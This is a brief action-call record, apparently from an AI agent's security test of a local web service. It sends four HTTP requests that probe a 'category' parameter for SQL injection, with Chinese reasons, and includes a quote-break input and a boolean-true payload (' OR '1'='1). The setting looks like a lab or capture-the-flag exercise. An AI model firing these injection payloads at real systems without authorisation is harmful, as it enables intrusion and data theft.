# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"secret_quote","params":{"max-body-size":1200,"query":{"category":"Secret'"},"timeout":10,"url":"http://127.0.0.1:32992/"},"reason":"单引号破坏 SQL 语句，观察报错回显","tool_name":"do_http_request"},{"identifier":"nature_quote","params":{"max-body-size":1200,"query":{"category":"Nature'"},"timeout":10,"url":"http://127.0.0.1:32992/"},"reason":"对照：Nature 单引号是否同样报错","tool_name":"do_http_request"},{"identifier":"lower_secret","params":{"max-body-size":1200,"query":{"category":"secret"},"timeout":10,"url":"http://127.0.0.1:32992/"},"reason":"小写 secret 是否被视为有效分类但被过滤","tool_name":"do_http_request"},{"identifier":"or_true","params":{"max-body-size":1200,"query":{"category":"' OR '1'='1"},"timeout":10,"url":"http://127.0.0.1:32992/"},"reason":"布尔真注入测试","tool_name":"do_http_request"}],"identifier":"sqli_probe_category"}
```

